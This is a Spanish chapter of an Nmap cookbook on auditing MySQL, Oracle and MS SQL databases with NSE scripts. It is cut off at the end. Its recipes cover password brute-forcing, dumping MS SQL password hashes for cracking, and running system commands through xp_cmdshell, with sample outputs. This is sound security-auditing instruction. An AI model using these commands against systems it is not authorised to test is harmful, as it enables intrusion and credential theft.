# Capítulo 6: Escaneo de bases de datos

[← Capítulo 5](05%20-%20Cap%C3%ADtulo%205%20-%20Escaneo%20de%20servidores%20web.md) | [Índice general](00%20-%20%C3%8Dndice%20general.md) | [Capítulo 7 →](07%20-%20Cap%C3%ADtulo%207%20-%20Escaneo%20de%20servidores%20de%20correo.md)

Las aplicaciones deben almacenar distintos tipos de información. Puede haber millones de registros que necesitan guardarse en algún lugar y deben almacenarse de forma segura. Los servicios de bases de datos son fundamentales porque ofrecen una forma práctica de gestionar la información, y existen APIs de programación disponibles para casi cualquier lenguaje y tipo de base de datos.

El **Nmap Scripting Engine (NSE)** ha incorporado soporte para numerosos servicios de bases de datos durante los últimos años. Los administradores de sistemas pueden automatizar varias tareas al trabajar con múltiples servidores de bases de datos, como ejecutar una consulta para conocer el estado de una aplicación. Por otro lado, proteger un servidor de bases de datos debe hacerse con cuidado y resulta crítico, ya que allí se almacena la información. Nmap también nos ayuda con los distintos scripts disponibles para automatizar tareas habituales de auditoría de seguridad, como comprobar contraseñas vacías de `root` o detectar configuraciones inseguras.

Este capítulo abarca distintos scripts NSE para las bases de datos relacionales más comunes, como MySQL, MS SQL y Oracle, así como algunas bases de datos NoSQL, como CouchDB, Apache Cassandra, Redis y MongoDB. Comenzamos presentando tareas sencillas, como obtener información de estado y listar bases de datos, tablas e instancias. También abordamos la auditoría de contraseñas por fuerza bruta para localizar contraseñas débiles —o, en algunos casos, ausencia total de contraseña— en bases de datos, ya que es un hallazgo frecuente durante las evaluaciones de pruebas de penetración. En este capítulo también hablaré sobre uno de mis scripts NSE favoritos, escrito para auditar configuraciones inseguras aplicando partes del benchmark de seguridad CIS para MySQL. Al finalizar este capítulo, sabrás cómo implementar distintas comprobaciones de seguridad e integridad en tus servicios de bases de datos.

Este capítulo cubre las siguientes recetas:

- Listar bases de datos MySQL
- Listar usuarios de MySQL
- Listar variables de MySQL
- Auditoría por fuerza bruta de contraseñas en MySQL
- Encontrar cuentas root con contraseña vacía en servidores MySQL
- Detectar configuraciones inseguras en servidores MySQL
- Auditoría por fuerza bruta de contraseñas en Oracle
- Auditoría por fuerza bruta de nombres SID en Oracle
- Obtener información de servidores MS SQL
- Auditoría por fuerza bruta de contraseñas en MS SQL
- Volcar hashes de contraseñas de servidores MS SQL
- Ejecutar comandos mediante xp_cmdshell en servidores MS SQL
- Encontrar cuentas de administrador del sistema con contraseñas vacías en servidores MS SQL
- Obtener información de servidores MS SQL con NTLM habilitado
- Obtener información de servidores MongoDB
- Detectar instancias de MongoDB sin autenticación habilitada
- Listar bases de datos MongoDB
- Listar bases de datos CouchDB
- Obtener estadísticas de bases de datos CouchDB
- Detectar bases de datos Cassandra sin autenticación habilitada
- Auditoría por fuerza bruta de contraseñas en Redis

## Listar bases de datos MySQL

Los servidores MySQL permiten almacenar múltiples bases de datos por instancia. Como administradores de sistemas con acceso legítimo o auditores de seguridad que acaban de obtener acceso al servidor, podemos listar las bases de datos disponibles con Nmap. Esto resulta especialmente útil cuando no disponemos de un cliente MySQL para comprobar rápidamente qué tipo de información se almacena en la base de datos.

Esta receta muestra cómo usar Nmap NSE para listar bases de datos en un servidor MySQL.

### Cómo hacerlo...

Abre una terminal e introduce el siguiente comando:

```bash
$ nmap -p3306 --script mysql-databases --script-args mysqluser=
<user>,mysqlpass=<password> <target>
```

Las bases de datos deberían aparecer listadas en los resultados del script:

```text
3306/tcp open   mysql
| mysql-databases:
|     information_schema
|     temp
|     websec
|     ids
|_    crm
```

### Cómo funciona...

Las opciones de Nmap `-p3306 --script mysql-databases --script-args mysqluser=<user>,mysqlpass=<password>` le indican a Nmap que intente conectarse al servidor MySQL con las credenciales proporcionadas (`--script-args mysqluser=<user>,mysqlpass=<password>`) y liste todas las bases de datos disponibles en el servidor con la ayuda del script NSE `mysql-databases`.

El script `mysql-databases` fue escrito por Patrik Karlsson para ayudar a los usuarios de Nmap a enumerar bases de datos en servidores MySQL.

### Hay más...

Para enumerar bases de datos si se encuentra una cuenta `root` con contraseña vacía, podemos usar el siguiente comando:

```bash
$ nmap -p3306 --script mysql-empty-password,mysql-databases <target>
```

El script intenta autenticarse primero con una contraseña vacía y, si tiene éxito, el script `mysql-databases` también se ejecuta usando esa misma cuenta vacía:

```text
PORT STATE SERVICE REASON
3306/tcp open    mysql               syn-ack
| mysql-brute:
|     Accounts:
|     root:gusanito - Valid credentials
|_    Statistics: Performed 49994 guesses in 110 seconds, average tps: 521.3
| mysql-databases:
|     information_schema
|     mysql
|     performance_schema
|_    sys
```

Si el servicio se ejecuta en un puerto distinto de `3306`, podemos usar la detección de servicios de Nmap (`-sV`) o indicar el puerto manualmente con el argumento `-p`:

```bash
$ nmap -sV --script mysql-databases <target>
$ nmap -p1111 -sV --script mysql-databases <target>
```

## Listar usuarios de MySQL

Los servidores MySQL admiten permisos granulares para acceder a las bases de datos. Si contamos con credenciales con acceso a la tabla `mysql.user`, podremos listar todos los usuarios del servidor MySQL. Por esta razón es importante configurar los permisos de usuario de la forma más restrictiva posible.

Esta receta muestra cómo usar Nmap para enumerar usuarios en servidores MySQL.

### Cómo hacerlo...

Abre tu terminal y ejecuta el siguiente comando:

```bash
$ nmap -p3306 --script mysql-users --script-args mysqluser=<username>,mysqlpass=<password> <target>
```

Si las credenciales proporcionadas tienen acceso a la tabla `mysql.user`, la lista de usuarios se incluirá en la salida del script:

```text
PORT    STATE  SERVICE
3306/tcp open   mysql
| mysql-users:
|     root
|     crm
|     web
|_    admin
```

### Cómo funciona...

Las opciones de Nmap `-p3306 --script mysql-users --script-args mysqluser=<user>,mysqlpass=<pass>` ejecutan el script `mysql-users` si se detecta un servidor MySQL en el puerto `3306`.

El script `mysql-users` fue aportado por Patrik Karlsson y enumera los nombres de usuario en servicios MySQL utilizando las credenciales de autenticación proporcionadas. Si no se especifican credenciales de autenticación mediante los argumentos del script (`--script-args mysqluser` y `mysqlpass`), intentará usar los resultados de `mysql-brute` y `mysql-empty-password`.

### Hay más...

Para enumerar bases de datos y usuarios en instalaciones de MySQL con cuentas `root` sin contraseña, utiliza el siguiente comando:

```bash
$ nmap -sV --script mysql-empty-password,mysql-databases,mysql-users
<target>
```

Si el servidor MySQL se ejecuta en un puerto distinto de `3306`, puedes usar el escaneo de servicios de Nmap (`-sV`) o indicar el puerto manualmente con el argumento `-p`:

```bash
$ nmap -sV --script mysql-users <target>
$ nmap -sV -p1345 --script mysql-users <target>
```

## Listar variables de MySQL

Los servidores MySQL cuentan con varias variables de entorno que los administradores de sistemas y desarrolladores web utilizan de distintas maneras. Esta receta muestra cómo usar Nmap para listar variables de entorno en servidores MySQL.

### Cómo hacerlo...

Abre tu terminal e introduce el siguiente comando:

```bash
$ nmap -p3306 --script mysql-variables --script-args mysqluser=<root>,mysqlpass=<pass> <target>
```

Las variables de MySQL aparecerán listadas en la salida del script:

```text
3306/tcp open   mysql
| mysql-variables:
|     auto_increment_increment: 1
|     auto_increment_offset: 1
|     automatic_sp_privileges: ON
|     back_log: 50
|     basedir: /usr/
|     binlog_cache_size: 32768
|     bulk_insert_buffer_size: 8388608
|     character_set_client: latin1
|     character_set_connection: latin1
|     character_set_database: latin1
|     version_comment: (Debian)
|     version_compile_machine: powerpc
|     version_compile_os: debian-linux-gnu
|_    wait_timeout: 28800
```

### Cómo funciona...

Las opciones `-p3306 --script mysql-variables --script-args mysqluser=<root>,mysqlpass=<pass>` hacen que Nmap ejecute el script `mysql-variables` si se detecta un servidor MySQL en el puerto `3306`.

El script `mysql-variables` fue aportado por Patrik Karlsson y utiliza los argumentos proporcionados al script (`--script-args mysqluser` y `mysqlpass`) como credenciales de autenticación frente a un servidor MySQL para intentar enumerar las variables de sistema disponibles.

### Hay más...

Si el servidor MySQL se ejecuta en un puerto distinto de `3306`, podemos usar la detección de servicios de Nmap o definir el puerto manualmente con el argumento `-p`:

```bash
$ nmap -sV --script mysql-variables <target>
$ nmap -p5555 -sV --script mysql-variables <target>
```

Para obtener bases de datos, nombres de usuario y variables de un servidor MySQL con una contraseña de `root` vacía, utiliza el siguiente comando:

```bash
$ nmap -sV --script mysql-variables,mysql-empty-password,mysql- databases,mysql-users <target>
```

## Auditoría por fuerza bruta de contraseñas en MySQL

Existen varios métodos para obtener nombres de usuario válidos de MySQL. Por ejemplo, en ocasiones los servidores web devuelven errores de conexión a la base de datos que revelan el nombre de usuario de MySQL utilizado por la aplicación web. Los auditores de seguridad pueden utilizar esta información para realizar auditorías de contraseñas por fuerza bruta y evaluar el acceso a información sensible si el servicio resulta accesible de forma remota.

Esta receta describe cómo ejecutar pruebas basadas en diccionario contra servidores MySQL con Nmap.

### Cómo hacerlo...

Para realizar una auditoría de contraseñas por fuerza bruta contra servidores MySQL, utiliza el siguiente comando:

```bash
$ nmap -p3306 --script mysql-brute <target>
```

Si se encuentran credenciales válidas, se incluirán en la sección de salida de `mysql-brute`:

```text
3306/tcp open    mysql
| mysql-brute:
|     root:<empty> => Valid credentials
|_    test:test => Valid credentials
```

### Cómo funciona...

El script `mysql-brute` fue escrito por *Patrik Karlsson* y resulta útil al auditar servidores MySQL en busca de contraseñas débiles. Realiza pruebas basadas en diccionario impulsadas por NSE para localizar credenciales válidas. La tasa de éxito dependerá obviamente del archivo de diccionario utilizado al ejecutar el script. No obstante, resulta muy eficaz cuando existen políticas de contraseñas deficientes y hay usuarios con contraseñas débiles.

### Hay más...

El servidor MySQL podría estar ejecutándose en un puerto no estándar. Puedes definir el puerto manualmente especificando el argumento `-p` o utilizando el argumento de detección de servicios de Nmap, `-sV`:

```bash
$ nmap -p1234 --script mysql-brute <target>
```

> [!important] Nota importante
> El script `mysql-brute` depende de la librería `brute`, que es altamente configurable. Consulta el *Apéndice B*, *Opciones de auditoría de contraseñas por fuerza bruta*, para conocer más sobre las opciones avanzadas disponibles.

## Encontrar cuentas root con contraseña vacía en servidores MySQL

Los administradores de sistemas noveles, el software autoinstalado y los usuarios distraídos suelen cometer el error de dejar la cuenta `root` de un servidor MySQL sin contraseña. Se trata de una vulnerabilidad de seguridad evidente que podría ser explotada por atacantes. Los auditores de seguridad y administradores de sistemas deben detectar estas instalaciones vulnerables antes de que lo haga un atacante real.

Esta receta te mostrará cómo usar Nmap para comprobar si existen contraseñas vacías de `root` en servidores MySQL.

### Cómo hacerlo...

Abre una terminal e introduce el siguiente comando:

```bash
$ nmap -p3306 --script mysql-empty-password <target>
```

Si las cuentas `root` o `anonymous` tienen una contraseña vacía, se mostrará en los resultados del script:

```text
| mysql-empty-password:
|_    root account has empty password
```

### Cómo funciona...

Las opciones `-p3306 --script mysql-empty-password` hacen que Nmap ejecute el script NSE `mysql-empty-password` si se detecta un servidor MySQL ejecutándose en el puerto `3306`.

El script `mysql-empty-password` fue aportado por *Patrik Karlsson*; se conecta a un servidor MySQL e intenta autenticarse con las cuentas `root` y `anonymous` utilizando una contraseña vacía.

### Hay más...

Para probar una lista personalizada de nombres de usuario, debes modificar `mysql-empty-password.nse`. El script NSE se encuentra en tu directorio de scripts. Localiza la siguiente línea en el archivo del script:

```lua
local users = {"", "root"}
```

Reemplázala con tu propia lista de nombres de usuario, como se muestra a continuación:

```lua
local users = {"plesk", "root","cpanel","test","db"}
```

Una vez modificado, simplemente guárdalo y ejecútalo como se mostró anteriormente:

```bash
$ nmap -sV --script mysql-empty-password <target>
$ nmap -p3311 -sV --script mysql-empty-password <target>
```

## Detectar configuraciones inseguras en servidores MySQL

Las configuraciones inseguras en las bases de datos pueden ser aprovechadas por atacantes. El **Center for Internet Security** (**CIS**) publica un benchmark de seguridad para MySQL, y Nmap puede utilizar este benchmark como base para auditar las configuraciones de seguridad de los servidores MySQL.

Esta receta muestra cómo detectar configuraciones inseguras en servidores MySQL con Nmap.

### Cómo hacerlo...

Para detectar configuraciones inseguras en servidores MySQL, introduce el siguiente comando:

```bash
$ nmap -p3306 --script mysql-audit --script-args 'mysql- audit.username="<username>",mysql-audit.password="<password>",mysql- audit.filename=/usr/local/share/nmap/nselib/data/mysql-cis.audit' <target>
```

Cada control de seguridad del benchmark CIS será revisado y se incluirá una etiqueta `PASS`, `FAIL` o `REVIEW` en los resultados, como se muestra a continuación:

```text
PORT STATE SERVICE
3306/tcp open   mysql
| mysql-audit:
|     CIS MySQL Benchmarks v1.0.2
|     3.1: Skip symbolic links => PASS
|     3.2: Logs not on system partition => PASS
|     3.2: Logs not on database partition => PASS
|     4.1: Supported version of MySQL => REVIEW
|     Version: 5.1.41-3ubuntu12.10
|     4.4: Remove test database => PASS
|     4.5: Change admin account name => FAIL
|     4.7: Verify Secure Password Hashes => PASS
|     4.9: Wildcards in user hostname => PASS
|     4.10: No blank passwords => PASS
|     4.11: Anonymous account => PASS
|     5.1: Access to mysql database => REVIEW
|     Verify the following users that have access to the MySQL database
|     5.2: Do not grant FILE privileges to non Admin users => PASS
|     5.3: Do not grant PROCESS privileges to non Admin users => PASS
|     5.4: Do not grant SUPER privileges to non Admin users => PASS
|     5.5: Do not grant SHUTDOWN privileges to non Admin users => PASS
|     5.6: Do not grant CREATE USER privileges to non Admin users
=> PASS
|     5.7: Do not grant RELOAD privileges to non Admin users => PASS
|     5.8: Do not grant GRANT privileges to non Admin users => PASS
6.2: Disable Load data local => FAIL
|     6.3: Disable old password hashing => PASS
|     6.4: Safe show database => FAIL
|     6.5: Secure auth => FAIL
|     6.6: Grant tables => FAIL
|     6.7: Skip merge => FAIL
|     6.8: Skip networking => FAIL
|     6.9: Safe user create => FAIL
|     6.10: Skip symbolic links => FAIL
|
|_    The audit was performed using the db-account: root
```

### Cómo funciona...

Las opciones `-p3306 --script mysql-audit` le indican a Nmap que ejecute el script NSE `mysql-audit` cuando se detecta un servidor MySQL en el puerto `3306`.

El script `mysql-audit` fue desarrollado por *Patrik Karlsson* y comprueba la existencia de configuraciones inseguras utilizando partes del benchmark CIS para MySQL. Además, es muy flexible y permite realizar comprobaciones personalizadas especificando reglas alternativas si deseas verificar controles distintos. El script requiere credenciales para ejecutar consultas y obtener la información de configuración que se contrastará con los controles de seguridad.

### Hay más...

Si tu servidor MySQL dispone de cuentas administrativas distintas de `root` y `debian-sys-maint`, debes localizar la siguiente línea en `<nmap_path>/nselib/data/mysql-cis.audit` y añadirlas al script:

```lua
local ADMIN_ACCOUNTS={"root", "debian-sys-maint". "web"}
```

Recuerda que puedes escribir tus propias reglas en un archivo independiente y utilizar el argumento de script `mysql-audit.fingerprintfile` para cargar tus reglas personalizadas. Las reglas de auditoría tienen un aspecto similar al siguiente:

```lua
test { id="3.1", desc="Skip symbolic links", sql="SHOW variables WHERE Variable_name = 'log_error' AND Value IS NOT NULL", check=function(rowstab)
return { status = not(isEmpty(rowstab[1])) }
end
}
```

Los servidores MySQL pueden ejecutarse en un puerto no estándar. Utiliza la detección de servicios de Nmap (`-sV`) o establece el puerto manualmente especificando el argumento de puerto (`-p`):

```bash
$ nmap -sV --script mysql-brute <target>
$ nmap -sV -p1234 --script mysql-brute <target>
```

## Auditoría por fuerza bruta de contraseñas en Oracle

Los administradores de sistemas que gestionan varias bases de datos a menudo necesitan comprobar la existencia de contraseñas débiles como parte de la política de la organización. Los auditores de pruebas de penetración también aprovechan las contraseñas débiles para obtener acceso no autorizado. Afortunadamente, Nmap NSE ofrece una forma de realizar auditorías remotas de contraseñas por fuerza bruta contra servidores de bases de datos Oracle.

Esta receta muestra cómo realizar una auditoría de contraseñas por fuerza bruta contra Oracle con Nmap.

### Cómo hacerlo...

Abre una terminal y ejecuta Nmap con el siguiente comando:

```bash
$ nmap -sV --script oracle-brute --script-args oracle-brute.sid=TEST
<target>
```

Cualquier credencial válida encontrada se incluirá en la sección de salida del script:

```text
PORT STATE SERVICE REASON
1521/tcp open   oracle     syn-ack
| oracle-brute:
|     Accounts
|     system:system => Valid credentials
|     Statistics
|_    Perfomed 103 guesses in 6 seconds, average tps: 17
```

### Cómo funciona...

Las opciones `-sV --script oracle-brute --script-args oracle-brute.sid=TEST` hacen que Nmap inicie el script `oracle-brute` contra la instancia con el SID `TEST` si se detecta un servidor Oracle.

El script `oracle-brute` fue enviado por *Patrik Karlsson* y ayuda a los auditores de pruebas de penetración y administradores de sistemas a lanzar ataques de diccionario contra servidores Oracle para intentar obtener credenciales válidas. Por defecto, utiliza la base de datos integrada de credenciales predeterminadas, pero se pueden proporcionar listas personalizadas de nombres de usuario y contraseñas.

### Hay más...

Actualiza el archivo `nselib/data/oracle-default-accounts.lst` para añadir cualquier cuenta predeterminada que quieras probar al ejecutar el script sin argumentos. Si deseas utilizar diccionarios distintos, usa los argumentos de script `userdb` y `passdb`:

```bash
$nmap --script oracle-brute --script-args oracle- brute.sid=TEST,userdb=<path to user db>,passdb=<path to pass db>
<target>
```

> [!important] Nota importante
> El script NSE `oracle-brute` depende de la biblioteca `brute`, que es altamente configurable. Consulta el *Apéndice B*, *Opciones de auditoría de contraseñas por fuerza bruta*, para conocer más sobre las opciones avanzadas disponibles.

## Auditoría por fuerza bruta de nombres SID en Oracle

Los nombres SID (*System Identifier*) de Oracle se utilizan para identificar instancias de bases de datos. Es posible abusar del servicio TNS *listener* para encontrar nombres SID válidos. Una vez conocido el nombre SID, se pueden realizar ataques de diccionario para intentar adivinar credenciales válidas.

Esta receta muestra cómo realizar ataques por fuerza bruta contra nombres SID de Oracle con Nmap.

### Cómo hacerlo...

Para realizar una auditoría por fuerza bruta de nombres SID de Oracle, utiliza el siguiente comando de Nmap:

```bash
$ nmap -sV --script oracle-sid-brute <target>
```

Todos los nombres SID encontrados se incluirán en la sección de salida del script NSE correspondiente a `oracle-sid-brute`:

```text
PORT STATE SERVICE REASON
1521/tcp open   oracle    syn-ack
| oracle-sid-brute:
|     orcl
|     prod
|_    devel
```

### Cómo funciona...

Las opciones `-sV --script oracle-sid-brute` le indican a Nmap que inicie la detección de servicios (`-sV`) y utilice el script NSE `oracle-sid-brute`. El script NSE `oracle-sid-brute` fue enviado por *Patrik Karlsson* para ayudar a los auditores de pruebas de penetración a enumerar nombres SID de Oracle mediante un ataque de diccionario contra el servicio TNS de Oracle. El script utiliza una lista de nombres SID comunes para intentar encontrar cuáles son válidos. Este script se ejecutará si un host tiene un servicio `oracle-tns` activo o el puerto TCP `1521` abierto.

### Hay más...

Por defecto, el script utiliza el diccionario integrado ubicado en `<nmap_path>/nselib/data/oracle-sids`, pero puedes especificar un archivo distinto mediante el argumento de script `oraclesids`:

```bash
$ nmap -sV --script oracle-sid-brute --script-args oraclesids=/home/calderpwn/sids.txt <target>
```

## Obtener información de servidores MS SQL

Los administradores de sistemas y los auditores de pruebas de penetración a menudo necesitan recopilar la mayor cantidad posible de información de los hosts en el entorno de red. Las bases de datos MS SQL son habituales en infraestructuras basadas en tecnologías Microsoft, y Nmap puede ayudarnos a recopilar información de ellas, como el número de versión, el producto y el nombre de la instancia.

Esta receta muestra cómo obtener información de servidores MS SQL con Nmap.

### Cómo hacerlo...

Para obtener información de un servidor MS SQL con Nmap, ejecuta el siguiente comando:

```bash
$ nmap -p1433 --script ms-sql-info <target>
```

La información del servidor MS SQL, como el nombre de la instancia, el número de versión y el puerto, se incluirá en la salida del script:

```text
PORT STATE SERVICE
1433/tcp open   ms-sql-s
Host script results:
| ms-sql-info:
|     Windows server name: CLDRN-PC
|     [192.168.1.102\MSSQLSERVER]
|     Instance name: MSSQLSERVER
|     Version: Microsoft SQL Server 2011
|     Version number: 11.00.1750.00
|     Product: Microsoft SQL Server 2011
|     TCP port: 1433
|_    Clustered: No
```

### Cómo funciona...

Los servidores MS SQL suelen ejecutarse en el puerto TCP `1433`. Utilizamos las opciones `-p1433 --script ms-sql-info` para iniciar el script NSE `ms-sql-info` si se detecta un servidor MS SQL ejecutándose en el puerto especificado.

El script `ms-sql-info` fue enviado por *Chris Woodbury* y *Thomas Buchanan*. Se conecta a un servidor MS SQL y recupera el nombre de la instancia, el nombre y número de versión, el nombre del producto, el nivel de *service pack*, la lista de parches, el puerto TCP/UDP y si forma parte de un clúster o no. Recopila esta información del servicio SQL Server Browser si está disponible (puerto UDP `1434`) o mediante una sonda directa al servicio.

### Hay más...

Si el puerto `445` está abierto, puedes utilizarlo para recuperar la información a través de *pipes* SMB. Es obligatorio establecer los argumentos `mssql.instance-name` o `mssql.instance-all`:

```bash
$ nmap -sV --script-args mssql.instance-name=MSSQLSERVER --script ms sql-info -p445 -v <target>
$ nmap -sV --script-args mssql.instance-all --script ms-sql-info -p445
-v <target>
```

La salida del script utilizando *pipes* SMB es muy similar:

```text
PORT STATE SERVICE    VERSION
445/tcp open    netbios-ssn
Host script results:
| ms-sql-info:
|     Windows server name: CLDRN-PC
|     [192.168.1.102\MSSQLSERVER]
|     Instance name: MSSQLSERVER
|     Version: Microsoft SQL Server 2011
|     Version number: 11.00.1750.00
|     Product: Microsoft SQL Server 2011
|     TCP port: 1433
|_    Clustered: No
```

#### Forzar únicamente los puertos escaneados en scripts NSE para MS SQL

Los scripts NSE `ms-sql-brute`, `ms-sql-config.nse`, `ms-sql-empty-password`, `ms-sql-hasdbaccess.nse`, `ms-sql-info.nse`, `ms-sql-query.nse`, `ms-sql-tables.nse` y `ms-sql-xp-cmdshell.nse` pueden intentar conectarse a puertos que no estaban incluidos en las opciones de escaneo originales. Para limitar a NSE a utilizar únicamente los puertos escaneados, usa el argumento `mssql.scanned-ports-only` de la siguiente manera:

```bash
$ nmap -p1433 --script-args mssql.scanned-ports-only --script ms-sql-*
-v <target>
```

## Auditoría por fuerza bruta de contraseñas en MS SQL

Los administradores de sistemas y los auditores de pruebas de penetración a menudo necesitan comprobar la existencia de contraseñas débiles como parte de la política de seguridad de la organización. Nmap puede ayudarnos a realizar ataques de diccionario contra servidores MS SQL.

Esta receta muestra cómo realizar una auditoría de contraseñas por fuerza bruta en servidores MS SQL con Nmap.

### Cómo hacerlo...

Para realizar una auditoría de contraseñas por fuerza bruta contra un servidor MS SQL, ejecuta el siguiente comando de Nmap:

```bash
$ nmap -p1433 --script ms-sql-brute <target>
```

Si se encuentra alguna cuenta válida, se incluirá en la sección de salida del script:

```text
PORT STATE SERVICE
1433/tcp open    ms-sql-s
| ms-sql-brute:
|     [192.168.1.102:1433]
|     Credentials found:
|_    sa:karate
```

### Cómo funciona...

Los servidores MS SQL suelen ejecutarse en el puerto TCP `1433`. Las opciones `-p1433 --script ms-sql-brute` inician el script NSE `ms-sql-brute` si se detecta un servidor MS SQL ejecutándose en el puerto `1433`.

El script `ms-sql-brute` fue escrito por *Patrik Karlsson*. Realiza una auditoría de contraseñas por fuerza bruta contra bases de datos MS SQL. Si no se pasan argumentos de script, utiliza una lista de nombres de usuario y contraseñas habituales incluida con Nmap. En ese caso, el comando anterior puede servir para encontrar instancias con cuentas comunes y contraseñas débiles. Para una prueba más exhaustiva, necesitarás usar una lista de contraseñas más amplia y personalizar la lista de usuarios. Por ejemplo, la cuenta de superadministrador (`sa`) del servicio MS SQL no está incluida en la lista predeterminada de nombres de usuario. Si estás trabajando con MS SQL (`mssql`), recomiendo encarecidamente incluir este nombre de usuario (`sa`) en la prueba. Una instancia `mssql` con acceso `sa` suele implicar ejecución de código en el host.

> [!important] Nota importante
> Este script depende de la biblioteca `mssql`. Puedes obtener más información sobre las opciones que admite en <https://nmap.org/nsedoc/lib/mssql.html>.

### Hay más...

Es posible que el servidor de bases de datos se esté ejecutando en un puerto no estándar. Puedes establecer el puerto manualmente especificando el argumento `-p` o utilizando la detección de servicios de Nmap:

```bash
$ nmap -sV --script ms-sql-brute <target>
$ nmap -sV -p 1234 --script ms-sql-brute <target>
```

Recuerda que, si un puerto SMB está abierto, podemos usar *pipes* SMB para ejecutar este script estableciendo los argumentos `mssql.instance-all` o `mssql.instance-name`:

```bash
$ nmap -p445 --script ms-sql-brute --script-args mssql.instance-all
<target>
```

> [!important] Nota importante
> El script NSE `ms-sql-brute` depende de la biblioteca `brute`, que es altamente configurable. Consulta el *Apéndice B*, *Opciones de auditoría de contraseñas por fuerza bruta*, para conocer más sobre las opciones avanzadas disponibles.

## Volcar hashes de contraseñas de servidores MS SQL

Tras obtener acceso a un servidor MS SQL, podemos volcar todos los hashes de contraseñas del servidor para comprometer otras cuentas. Nmap puede ayudarnos a recuperar estos hashes en un formato compatible con herramientas populares de *cracking*, como John the Ripper.

Esta receta muestra cómo volcar los hashes de contraseñas de un servidor MS SQL con Nmap.

### Cómo hacerlo...

Para volcar todos los hashes de contraseñas de un servidor MS SQL con una contraseña vacía en la cuenta de administrador del sistema, ejecuta el siguiente comando de Nmap:

```bash
$ nmap -p1433 --script ms-sql-empty-password,ms-sql-dump-hashes
<target>
```

Los hashes de contraseñas se incluirán en la sección de salida del script:

```text
PORT     STATE SERVICE  VERSION
1433/tcp open   ms-sql-s Microsoft SQL Server 2011 Service Info: CPE: cpe:/o:microsoft:windows
Host script results:
| ms-sql-empty-password:
|   [192.168.1.102\MSSQLSERVER]
|_    sa:<empty> => Login Success
| ms-sql-dump-hashes:
| [192.168.1.102\MSSQLSERVER]
| sa:0x020039AE3752898DF2D260F2D4DC7F09AB9E47BAB2EA3E1A472F4
9520C26E206D0613E34E92BF929F53C463C5B7DED53738A7FC0790DD68CF1
565469207A50F98998C7E5C610
|
##MS_PolicyEventProcessingLogin##:0x0200BB8897EC23F14FC9
FB8BFB0A9 6B2F541ED81F1103FD0FECB94D269BE15889377B69AEE491630
7F3701C4A61F0D FD9946209258A4519FE16D9204580068D2011F8FBA7AD4
|_
##MS_PolicyTsqlExecutionLogin##:0x0200FEAF95E21A02AE55D76F680
67DB0 2DB59AE84FAD97EBA7461CB103361598D3683688F83019E
931442EC3FB6342050EFE6ACE4E9568F69D4FD4557C2C443243E240E66E10
```

La lista de hashes se incluirá en los resultados del escaneo. El script no admite escribir los resultados directamente en un archivo; deberás analizar la información manualmente.

### Cómo funciona...

Los servidores MS SQL suelen ejecutarse en el puerto TCP `1433`. Las opciones `-p1433 --script ms-sql-empty-password`, `ms-sql-dump-hashes` inician primero el script `ms-sql-empty-password`, que busca una cuenta de administrador del sistema con contraseña vacía, y a continuación ejecutan el script `ms-sql-dump-hashes` si se detecta un servidor MS SQL en el puerto `1433`.

El script `ms-sql-dump-hashes` fue escrito por Patrik Karlsson y su función es recuperar los hashes de contraseñas de servidores MS SQL en un formato utilizable por herramientas de *cracking* como John the Ripper.

> [!important] Nota importante
> Este script depende de la biblioteca `mssql`. Puedes obtener más información sobre ella en <https://nmap.org/nsedoc/lib/mssql.html>.

### Hay más...

Para utilizar un nombre de usuario y una contraseña específicos en MySQL, usa los argumentos de script `username` y `password`:

```bash
$ nmap -p1433 --script ms-sql-dump-hashes --script-args username=<user>,password=<password> <target>
```

Si un puerto SMB está abierto, puedes utilizarlo para ejecutar este script mediante *pipes* SMB estableciendo las opciones `mssql.instance-all` o `mssql.instance-name`:

```text
PORT STATE SERVICE
445/tcp open     microsoft-ds
Host script results:
| ms-sql-empty-password:
|     [192.168.1.102\MSSQLSERVER]
|_    sa:<empty> => Login Success
| ms-sql-dump-hashes:
| [192.168.1.102\MSSQLSERVER]
| sa:0x020039AE3752898DF2D260F2D4DC7F09AB9E47BAB2EA3E1A472F
49520C26E206D0613E34E92BF929F53C463C5B7DED53738A7FC0790DD68
CF1565469207A50F98998C7E5C610
|
##MS_PolicyEventProcessingLogin##:0x0200BB8897EC23F14FC9FB8BFB0A 96B2F541ED81F1103FD0FECB94D269BE15889377B69AEE4916307F3701C4A61
F0D FD9946209258A4519FE16D9204580068D2011F8FBA7AD4
|_
##MS_PolicyTsqlExecutionLogin##:0x0200FEAF95E21A02AE55D76
F68067DB 02DB59AE84FAD97EBA7461CB103361598D3683688F83019E931442
EC3FB6342050 EFE6ACE4E9568F69D4FD4557C2C443243E240E66E10
```

## Ejecutar comandos mediante xp_cmdshell en servidores MS SQL

Los servidores MS SQL disponen de un procedimiento almacenado llamado `xp_cmdshell` que permite a los programadores ejecutar comandos en el sistema local. Esta característica está habilitada en muchos entornos y resulta extremadamente peligrosa si un atacante obtiene acceso a un par de credenciales, especialmente si se trata de la cuenta de superadministrador de MS SQL, que posee privilegios de sistema.

Esta receta muestra cómo ejecutar comandos de Windows a través de servidores MS SQL con Nmap.

### Cómo hacerlo...

Abre tu terminal e introduce el siguiente comando de Nmap para comprobar si `xp_cmdshell` está habilitado:

```bash
$ nmap --script-args 'mssql.username="<user>",mssql.password="<password>"' --script ms-sql- xp-cmdshell -p1433 <target>
```

Si algo sale mal se devolverá un mensaje de error. De lo contrario, deberías ver la salida del comando que especificaste si se ejecutó correctamente:

```text
PORT STATE SERVICE   VERSION
1433/tcp open   ms-sql-s Microsoft SQL Server 2011 11.00.1750.00
| ms-sql-xp-cmdshell:
|     [192.168.1.102:1433]
|     Command: net user
|     output
|     ======
|
|     User accounts for \\
|
|     -----------------------------------------------------------
---------------
|     Administrator  cldrn Guest
|     postgres
|     The command completed with one or more errors.
|
|_
```

### Cómo funciona...

Los servidores MS SQL suelen ejecutarse en el puerto TCP `1433`. Las opciones `--script-args 'mssql.username="<user>"`,`mssql.password=""' --script ms-sql-xp-cmdshell -p1433` hacen que Nmap inicie el script `ms-sql-xp-cmdshell` y establezca las credenciales de autenticación que se utilizarán si hay un servidor MS SQL ejecutándose en el puerto `1433`.

El script `ms-sql-xp-cmdshell` fue escrito por *Patrik Karlsson*. Intenta ejecutar un comando del sistema operativo a través del procedimiento almacenado `xp_cmdshell` para comprobar si está habilitado. El script puede utilizarse para enviar comandos arbitrarios a los hosts mediante MS SQL.

> [!important] Nota importante
> Este script depende de la biblioteca `mssql`. Puedes obtener más información sobre ella en <https://nmap.org/nsedoc/lib/mssql.html>.

### Hay más...

